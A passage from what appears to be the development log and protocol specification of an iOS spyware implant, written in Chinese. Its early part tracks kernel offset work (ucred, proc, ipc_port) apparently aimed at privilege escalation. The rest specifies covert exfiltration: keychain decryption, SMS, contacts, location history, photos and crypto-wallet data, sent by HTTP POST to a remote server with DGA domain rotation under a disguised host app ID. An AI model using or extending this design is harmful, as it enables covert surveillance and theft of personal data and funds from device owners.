libxpf 7 个 `kernelStruct.*` 锚点里没有 ucred）→ `OffsetProviderRuntimeXpf` 的 `UcredUID()/RUID()/SVUID()/GID()/Groups()` 仍 0（测试断言 `Candidate(kXpfUcredUID)==0x18` 而 `provider->UcredUID()!=0x18`）。新增 `tests/test_round102_globals_struct_layout.py`（122 断言 + g++ driver 252 断言：静态对拍基线 `a4d4857` 行数 407 → 465、FieldSources 19 条与 status 分布、header:line 引用文件存在且行号在范围内、`ipc_port.h` 无 `ip_rights`、SOURCE.md/CMakeLists；driver `#include` 了 `VersionedOffsetProvider.cpp` 以 `dynamic_cast<OffsetProviderRuntimeXpf*>` 测诊断 getter，fake libxpf 真跑：未设 kernelcache_path 全 0 → 设后 `XpfGlobalResolvedCount()==4` / `XpfGlobalAppliedCount()==4` / `Allproc()==0x123456` / `GlobalField(ProcStructSize)==0x600` / `VMMapPmap==0x48` / `MacLabelSet==0xffff00001234` / 未命中项 0+false / 越界安全 / `TaskItkSpace()==0x388` 且 `UcredUID()==0`；17/18/26 共用缓存；iOS 14 硬编码表 `Allproc()==0`、`TaskItkSpace()==0x380`、`UcredGID()==0x24`；`ComputeOffsets` 14 字段逐项偏移 + 对齐用例 + 非法参数；stdout 含 `libxpf resolved 4/14 global item(s)`、`libxpf global[0] = 0x123456`、`applied 4 libxpf-resolved global item(s)`）。`tests/test_round100_xpf_runtime_wiring.py` 行数断言 407 → 465 同步。回归 `test_round100_xpf_runtime_wiring`(78+40) / `test_round101_xpf_offset_evidence`(79+233) / `test_xpf_patchfinder_refactor`(53) / `test_xpf_useroffset`(68+151) / `test_globals_behavior`(98+251) / `test_sample_offsets`(118+293) / `test_status_offsets`(210+51) / `test_version_coverage`(70+72) 全 fails=0。详见 `reports/round102_globals_and_struct_layout.md`。
> 第 103 轮（ucred 5 候选进门禁：未校验状态 + 锚点校验口，候选不外露；10 个 config-dependent 偏移不依赖 clang 宏展开 8/10 + 2 阻断；KernelTextBase/KernelSlide 依据查证仍 0）：`include/kernel/KernelStructLayout.h`（77 → 133 行，+56）——新增 `enum VerifyState { kVerifyNoCandidate=0, kVerifyUnverified=1, kVerifyAnchored=2, kVerifyConflict=3 }` + `VerifyStateName(int)`（越界 nullptr）；`struct AnchorValue { const char* sample_name; uint64_t value; }` + `AnchorCheck(const AnchorValue* anchors, int n, int* out_states)`（每次调用先重置：candidate→Unverified / 其余→NoCandidate；对每个 candidate 项按 sample_name 同名比对：无同名保持 Unverified、值==候选→Anchored、值!=候选→Conflict，同名只取第一条；out_states 可 nullptr；返回 Anchored 数）；`VerifyStateOf(int)`（越界 kVerifyNoCandidate）/ `UnverifiedCount()`（默认 5）/ `ResetVerifyState()` / `VerifiedCount()`（**只数 state==kVerifyAnchored**，默认 0）；新增 `struct ConfigBranch { sample_name; condition; uint64_t value; bool resolved; basis; }` + `ConfigBranches(int* count)`（10 条，顺序 == `kFieldSources` 中 config-dependent 出现顺序：off_proc_p_proc_ro / off_proc_ro_p_ucred / off_proc_ro_pr_task / off_proc_p_pid / off_proc_p_list_le_next / off_task_map / off_ipc_port_ip_kobject / off_ipc_port_ip_nsrequest / off_vm_map_hdr / off_vm_map_entry_links_next）+ `kConfigBranchCount = 10`（static_assert 对表长）+ `ConfigResolved(int field_index, uint64_t* out_value)`（入参是 19 项下标：先判 Status=="config-dependent"，再按 sample_name 查 10 条、`!resolved → false`）/ `ConfigResolvedCount()`（==8）/ `ConfigCondition(int)`（越界 nullptr；非 config-dependent → nullptr）；注释写明条件基线（arm64 RELEASE、`__x86_64__` 未定义 → `LCK_MTX_USE_ARCH 0`、`DEVELOPMENT||DEBUG` 未定义、`OS_REFCNT_DEBUG` 未定义、`MACH_KERNEL_PRIVATE=1`）并指向 `tools/xnu_layout_expand.py` 对拍；`src/kernel/KernelStructLayout.cpp`（226 → 421 行，+195）——`static const ConfigBranch kConfigBranches[10]`（`static_assert(== kConfigBranchCount)`）：off_proc_p_proc_ro 0x18 resolved（union{LIST_ENTRY(proc) 16B; smr_node 16B}@0x00 + p_pptr 8B@0x10 → p_proc_ro@0x18）；off_proc_ro_p_ucred 0x28 resolved（`__xnu_struct_group` C++ 分支 `bsd/sys_cdefs.h:1321-1334` → pr_proc@0 / pr_task@8 / union@0x10，proc_ro_data 内 p_uniqueid 8@+0、p_idversion 4@+8、p_orig_ppid 4@+0xc、p_orig_ppidversion 4@+0x10、p_csflags 4@+0x14、p_ucred(SMR 8B align8)@+0x18 → 0x10+0x18=0x28）；off_proc_ro_pr_task 0x08 resolved；off_proc_p_pid 0x60 resolved（union16@0, p_pptr@0x10, p_proc_ro@0x18, 9×4B@0x20..0x44, pad@0x44, p_puniqueid 8@0x48, p_mlock(lck_mtx_t 16B, arm64 LCK_MTX_USE_ARCH=0→lck_mtx_s 16B)@0x50 → p_pid@0x60）；off_proc_p_list_le_next 0x00 resolved（proc 首 union 首成员 p_list → LIST_ENTRY.le_next@0x00；与硬编码表 0x08 差 8B 如实记录不改表）；off_task_map 0x28 resolved（lock(lck_mtx_t 16B)@0x00, ref_count(os_refcnt_t 4B, OS_REFCNT_DEBUG 未定义)@0x10, 4×bool@0x14, vtimers@0x18, loadTag@0x1c, task_uniqueid 8@0x20 → map@0x28；DEVELOPMENT||DEBUG 假→无 ref_group/ref_group_lock）；off_ipc_port_ip_kobject unresolved（`osfmk_ipc_ipc_object.h:220` union 位域跨 enum/uint8_t/bool 三种基类型打不了；`osfmk_kern_waitq.h:272-316` WAITQ_FLAGS 位域 + hw_lck_ticket_t(osfmk/arm/lock_types.h 未抓) + union 含 priority_queue_sched_max；`osfmk_ipc_ipc_mqueue.h:83-116` 依赖 struct klist(bsd/sys/event.h 未抓)；WQ_OPAQUE_SIZE 40 不能当偏移依据）；off_ipc_port_ip_nsrequest unresolved（`ipc_port.h:162-166` 与 ip_kobject 同一个 union → 同偏移，阻断同上）；off_vm_map_hdr 0x10 resolved（`struct _vm_map{ lck_rw_t lock; vm_map_header hdr; }`，lck_rw_t arm64 16B）；off_vm_map_entry_links_next 0x08 resolved（`vm_map_links{ prev:48|waiters:1 8B 存储单元@0x00; next@0x08 }`，VM_MAP_STORE_USE_RB 不影响 links）；新增 4 函数实现（ConfigBranches / ConfigResolved / ConfigResolvedCount / ConfigCondition）；VerifyState 静态表 + AnchorCheck 实现（252 行起）；`src/kernel/VersionedOffsetProvider.cpp`（465 → 545 行，+80）——`OffsetProviderRuntimeXpf` 内 `SampleOverrideCount()` 前新增候选诊断口（**候选不写 fields_、19 个 getter 仍读 fields_ → UcredUID() 等默认 0**）：`CandidateFieldCount()` / `CandidateOffset(int,uint64_t*)` / `CandidateState(int)` / `CandidateStateName(int)` / `UnverifiedCandidateCount()` / `VerifiedCount()` / `AnchorVerify(const KernelStructLayout::AnchorValue*, int)` / `AnchorVerifyWithGlobals()`（用 global_found_ 命中的 `XpfPatchfinder::GlobalItemNames()` 14 项当锚点，无 ucred 名 → 0）/ `AnchorVerifyWithStaticTable(int major)`（`IosTableForMajor` 取 `kIosOffsetTables` 的 ucred 5 项 → iOS15/16 anchored 4 + `UcredGID` 冲突（表 0x24 vs 候选 0x28），未知 major → nullptr → AnchorCheck 重置返回 0）；`KernelTextBase()`/`KernelSlide()` 两分支注释补查证出处（xnu 头：`osfmk/arm64/arm_vm_init.c:105 vm_kernel_slide` / `:125-127 gVirtBase/gPhysBase/gPhysSize` / `:395/:420 phystokv` / `:1826-1827` / `osfmk/arm64/machine_routines.c:1913 slid_vaddr = vaddr + vm_kernel_slide`；libxpf strings 有 `kernelSymbol.gVirtBase` 等但不在 `kGlobalItemNames[14]`、`kernelSymbol.*` 经 ResolveItem 是符号地址非变量值、无内核内存读）→ **两处仍 return 0 不猜**；新增 `tools/xnu_layout_expand.py`（宏展开规则表 `__xnu_struct_group` / `SMR_POINTER` / `LIST_ENTRY` / `smr_node` / `XNU_PTRAUTH_SIGNED_PTR` / `decl_lck_mtx_data` / `lck_mtx_t(LCK_MTX_USE_ARCH)` / `lck_mtx_state_t` / `lck_rw_t` / `os_refcnt_t` + AAPCS64 布局计算；`--tsv` 打 sample_name/value/resolved/condition；`--check` 自检输出 `resolved 8 / 10`）；新增 `recovered/xnu-12377/round103/`（17 个头文件 + `SHA256SUMS.txt`：cdefs / queue / refcnt / refcnt_internal / arm_vm_init.c / machine_routines.c/h / ipc_mqueue / ipc_object / circle_queue / lock_mtx / lock_rw / lock_types / queue / smr_types / waitq / vm_map_store_internal）；新增 `tests/test_round103_struct_layout_verify.py`（155 断言 + g++ driver 157 断言：行数 133/421/545、头 API 逐条、`kConfigBranches` 10 条对拍脚本 `--tsv`/`--check` 输出、宏关键词与 header:line 关键行、17 文件 SHA256 现场算、provider 注释关键词、`KernelTextBase/Slide` 仍 return 0 ≥2 处、候选不写 fields_、ucred getter 仍读 fields_；driver 默认 5 Unverified / VerifiedCount 0 / 5 getter 0 → `AnchorVerifyWithStaticTable(15)==4` 且 VerifiedCount 4 且 GID Conflict → AnchorVerify==4 → ResetVerifyState → `AnchorVerifyWithGlobals()==0` → `AnchorVerifyWithStaticTable(11)==0` → KernelTextBase/Slide 0 → ConfigResolved 8 真 / 2 false / 越界 false / ConfigResolvedCount 8；stdout 含 `anchored=4` / `static15 anchored=4 verified=4` / `globals anchored=0`）；`tests/test_round102_globals_struct_layout.py` 行数断言 465→545 / 77→133 / 226→421；`tests/test_round100_xpf_runtime_wiring.py` 行数 465→545 且 `XpfPatchfinder::` 计数 2→3（第 102 轮 GlobalItemNames 调用）；回归 `test_round102_globals_struct_layout`(122+252) / `test_round101_xpf_offset_evidence`(79+233) / `test_round100_xpf_runtime_wiring`(78+40) / `test_xpf_patchfinder_refactor`(53) / `test_xpf_useroffset`(68+151) / `test_globals_behavior`(98+251) / `test_sample_offsets`(118+293) / `test_status_offsets`(210+51) / `test_version_coverage`(70+72) 全 fails=0。差异如实记录不改表：p_list_le_next 头算 0x00 vs 表 0x08、p_pid 0x60 vs 表 0x68、ucred_gid 0x28 vs 表 0x24。详见 `reports/round103_struct_layout_verify.md`。
> 第 104 轮（补抓 xnu-12377 缺失头 → ipc_port 的 ip_kobject / ip_nsrequest 展开为 0x58，config-dependent 10/10 全 resolved）：`recovered/xnu-12377/round104/` 新增 6 个头 + `SHA256SUMS.txt`（`bsd_sys_event.h` = `bsd/sys/event.h` :375 `SLIST_HEAD(klist, knote)` → struct klist 8B；`osfmk_kern_ticket_lock.h` = `osfmk/kern/ticket_lock.h` :116-131 `hw_lck_ticket_t` 4B union —— 纠正第 103 轮 blocker 的「osfmk/arm/lock_types.h」说法：该路径 404，`osfmk_arm_lock.h` 只是 deprecated stub；`osfmk_ipc_ipc_types.h` = `osfmk/ipc/ipc_types.h` :219 `__enum_decl(ipc_object_type_t, uint8_t, …)` 1 字节 enum；`osfmk_kern_priority_queue.h` = `osfmk/kern/priority_queue.h` :271 `priority_queue_sched_max`（1 指针）；`osfmk_kern_mpsc_queue.h` = `osfmk/kern/mpsc_queue.h` :50-56 `mpsc_queue_chain`（1 指针）；`osfmk_arm_lock.h` = `osfmk/arm/lock.h`）；新增 `tools/xnu_ipc_port_layout_probe.c`（178 行，本地 gcc 探针，正式保留，编译须 `-DWQ_OPAQUE_ALIGN=16`）：`sizeof(ipc_object)=16 align8` / `sizeof(waitq)=32 align16` / `sizeof(ipc_mqueue)=32` / `sizeof(ipc_port)=160 align16`，**`offsetof(ipc_port, ip_kobject)=0x58 == offsetof(ipc_port, ip_nsrequest)`**（`ipc_port.h:163-166` 同一 union）；算式：ip_object 16B@0x00 → union{WAITQ_FLAGS 4B; struct waitq 32B align16（WAITQ_FLAGS 4B@0 + hw_lck_ticket_t 4B@4 + waitq_padding[4-4]=0 长度数组@8 + queue union 8B@8 + links union 8B@0x10 = 24B 向上对齐 16 = 32B）}@0x10 → ip_messages（ipc_mqueue 32B：imq_messages 8@0 + imq_seqno 4@8 + imq_receiver_name 4@0xc + imq_msgcount 2@0x10 + imq_qlimit 2@0x12 + imq_context 4@0x14 + union{struct klist 8B; 4×指针}@0x18）=32B@0x30 → ip_receiver union 8B@0x50 → ip_kobject union@0x58（链式 0x10+32=0x30 / 0x30+32=0x50 / 0x50+8=0x58）；`tools/xnu_layout_expand.py`（355 → 448 行）——`STRUCTS` 补 `struct ipc_object` / `hw_lck_ticket_t` / `struct waitq` / `struct klist` / `struct ipc_mqueue`，新增 `IPC_PORT_PREFIX` 5 段与 `STRUCT_ALIGNMENTS={"struct waitq":16}`（`size_align_of` 计入结构级 aligned(N)，`layout`/`field_offsets` 对齐上限 8→16 —— 不处理 16 对齐会算成 0x50），`BLOCKED{}` 改 `RESOLVED_104{}` 溯源，idx14/idx16 → 0x58 resolved，`--check` 期望 10/10，输出 `resolved 10 / 10   unresolved 0`；`src/kernel/KernelStructLayout.cpp`（421 → 438 行）——`kConfigBranches` idx14 `off_ipc_port_ip_kobject` / idx16 `off_ipc_port_ip_nsrequest` 由 `0, false`（阻断）改 `0x58, true` 并补全 condition + basis（点名 `ipc_object.h:220-249` / `waitq.h:272-283,305-308` / `ticket_lock.h:116-131` / `ipc_mqueue.h:83-116` / `event.h:375` / `ipc_port.h:119-166` + 探针命令与 offsetof 结果），`ConfigResolvedCount()` → 10；`include/kernel/KernelStructLayout.h`（133 → 137 行）——`ConfigResolvedCount` 注释 8/10 → 10/10 + 第 104 轮说明段；新增 `tests/test_round104_ipc_port_offsets.py`（111 断言 + g++ driver 58 断言：6 头 SHA256 现场对拍、关键定义在 ticket_lock.h/event.h/ipc_types.h、kConfigBranches idx14/16==0x58 true 且无「阻断」残留、脚本 `--tsv`/`--check`、gcc 探针真编译真跑 offsetof 0x58 + 链式自洽、driver 直调 ConfigResolved(14/16)==0x58 且其余 8 项不变 + 门禁语义不变 CandidateCount 5 / UnverifiedCount 5 / VerifiedCount 0），`tests/test_round103_struct_layout_verify.py` 同步（CONFIG_EXPECT 10 项 / CONFIG_BLOCKED=[] / ConfigResolvedCount 10 / n_res 10 / n_blk 0 / idx14,16==0x58 / 行数 137,438）→ 157 checks + driver 157 asserts fails=0；`recovered/xnu-12377/SOURCE.md` 补第 104 轮抓取表 + 关键行号 + 探针实测表；`reports/round104_ipc_port_offsets.md`。第 103 轮 2 项阻断全部解除，config-dependent 10/10 resolved；差异如实记录不改硬编码表（p_list_le_next 0x00 vs 0x08、p_pid 0x60 vs 0x68、ucred cr_gid 0x28 vs 0x24）。详见 `reports/round104_ipc_port_offsets.md`。

### 1.4 数据传输

```
设备端日志: "Transfer started."
设备端日志: "Sending file: %@" (文件系统模式)
设备端发送: 二进制数据流 (直到连接关闭)

完成:
  设备端日志: "Finished file transfer."
  设备端日志: "Transfer finished with code: %d"
  设备端调用 ServerOnFinishTransfer
  设备端关闭连接

错误:
  设备端日志: "Got error while sending data."
  设备端日志: "Transfer unexpectedly failed: %@"
  设备端日志: "transfer error" / "transfer timeout" / "Transfer failed."
```

### 1.5 文件系统模式细节

- 使用 `libarchive` 创建 tar.gz 流
- 直接写入 socket fd (`archive_write_open_fd(ar, client_fd)`)
- 支持 gzip 压缩 (`archive_write_add_filter_gzip`)
- 格式: pax restricted (`archive_write_set_format_pax_restricted`)
- 遍历策略由 `FilesystemTraversalPolicy` 控制

### 1.6 钥匙串模式细节

- 复制 `/private/var/Keychains/keychain-2.db` 到临时目录
- 使用 `AgentKeyUnwrapper` 通过 AppleKeyStore 硬件解密
- 导出为 XML 格式 (`keychain_export.xml`)
- 支持 V3/V9/V11 三种钥匙串版本

### 1.7 upload 命令细节

`upload` 命令触发设备将已采集的数据上传到远程服务器：

```
客户端发送:
  upload\n
  <type>\n          (可选, 不指定则上传全部)

设备端响应:
  {"status":"ok","uploaded":["metadata","keychain"]}
```

支持的上传类型（8 个，与 `UploadServerOnNewSession:type:` 的 `kCollectors` 5 项 + 内联的 metadata/keychain/filesystem 对应）：

- `metadata` - 设备元数据 (JSON)
- `keychain` - 钥匙串 (XML)
- `filesystem` - 文件系统 (tar.gz；需再给一行路径)
- `memo` - 备忘录 (XML)
- `sms` - 短信 (XML)
- `contacts` - 通讯录 (VCF)
- `wallet` - 加密货币钱包 (JSON)
- `location` - 位置历史 (JSON)

> `thumbnail` 等其它 HTTP 上传类型见 §2.7（服务端白名单 17 类），不在本地 `upload` 命令的类型表内。

上传目标 URL 由 `SimpleUploader` 运行时配置，支持 MonthlyCycleDGA 域名轮换。

---

## 二、远程上传协议（设备 → 远程服务器）

### 2.1 HTTP 请求

```
POST http://<server>/upload/<type> HTTP/1.1
Host: <server>
Content-Type: application/octet-stream
X-OS-Version: <iOS版本>
X-Bundle-ID: <宿主App Bundle ID>
acquisition-id: <UUID>
Content-Length: <文件大小>

<二进制文件内容>
```

### 2.2 URL 构建

- 基础 URL 运行时确定: `http://%@` (NSString stringWithFormat)
- 路径: `/upload/<type>`
- type 包括: `filesystem`, `keychain`, `metadata`, `thumbnail`, `file`

### 2.3 HTTP 头说明

| 头 | 说明 | 示例 |
|----|------|------|
| `X-OS-Version` | iOS 系统版本 | `15.4.1` |
| `X-Bundle-ID` | 宿主应用 Bundle ID | `org.cocos2d.demo` |
| `acquisition-id` | 本次采集唯一 ID | `UUID字符串` |
| `Content-Type` | 固定值 | `application/octet-stream` |

### 2.4 上传类型

| type | 内容 | 格式 |
|------|------|------|
| `filesystem` | 文件系统归档 | tar.gz |
| `keychain` | 钥匙串导出 | XML |
| `metadata` | 设备元数据 | JSON |
| `thumbnail` | 缩略图批量 | 多个文件 |
| `file` | 单个文件 | 原始二进制 |

### 2.5 批量上传

- `SimpleUploader uploadThumbBatch:` 批量上传缩略图
- 每个文件单独一个 POST 请求
- 使用 `NSURLSession` 异步上传
- 超时: 30 秒 (`setTimeoutIntervalForRequest:30`)

### 2.6 服务器响应

```
成功 (HTTP 200):
  {"status":"ok","file_id":"<uuid>","size":<bytes>}

失败 (HTTP 4xx/5xx):
  {"error":"<error_type>","message":"<description>"}

速率限制 (HTTP 429):
  {"error":"rate_limit","retry_after":<seconds>}

文件过大 (HTTP 413):
  {"error":"file_too_large","max_mb":<limit>}
```

### 2.7 上传类型完整列表

| type | 内容 | 格式 | 扩展名 |
|------|------|------|--------|
| `filesystem` | 文件系统归档 | tar.gz | .tar.gz |
| `keychain` | 钥匙串导出 | XML | .xml |
| `metadata` | 设备元数据 | JSON | .json |
| `thumbnail` | 缩略图批量 | JPG | .jpg |
| `file` | 单个文件 | 原始二进制 | .bin |
| `plist` | 配置文件 | plist | .plist |
| `database` | 数据库文件 | SQLite | .db |
| `memo` | 备忘录 | XML | .xml |
| `private_key` | 私钥信息 | JSON | .json |
| `sms` | 短信 | XML | .xml |
| `call_log` | 通话记录 | XML | .xml |
| `contacts` | 通讯录 | VCF | .vcf |
| `photo` | 照片 | JPG | .jpg |
| `video` | 视频 | MP4 | .mp4 |
| `location` | 位置历史 | JSON | .json |
| `browser` | 浏览器数据 | tar.gz | .tar.gz |
| `wallet` | 加密货币钱包 | JSON | .json |

---

## 三、数据收集器 (DataCollector)

### 3.1 定向收集

`DataCollector_CreateTargetedTarGz` 创建定向 tar.gz 归档，包含：

- 加密货币钱包数据 (Phantom/Coinbase/BitKeep/Coin98/Exodus/OneKey)
- 系统数据库 (keychain-2.db, sms.db, AddressBook)
- 应用配置 (plist 文件)
- 缩略图索引 (thumb_index.db, photo_index26.db)

### 3.2 无限制文件系统

`gUnrestrictedFilesystem` 全局变量控制是否启用无限制文件系统访问（提权后启用）。

---

## 四、设备标识

### 4.1 UUID

- `get_device_uuid()` 获取设备 UUID
- 缓存: `cachedUUID` 静态变量
- 持久化: `save_uuid_to_keychain()` 存入钥匙串
- 用于 `acquisition-id` HTTP 头

### 4.2 设备信息

`IOSDeviceInfo` 类提供:
- `GetDeviceName` — 设备名称
- `GetDeviceType` — 设备型号 (iPhone12,1)
- `GetIOSVersion` — iOS 版本
- `GetSerialNumber` — 序列号
- `GetUDID` — UDID
- `IsLockscreenOn` — 锁屏状态
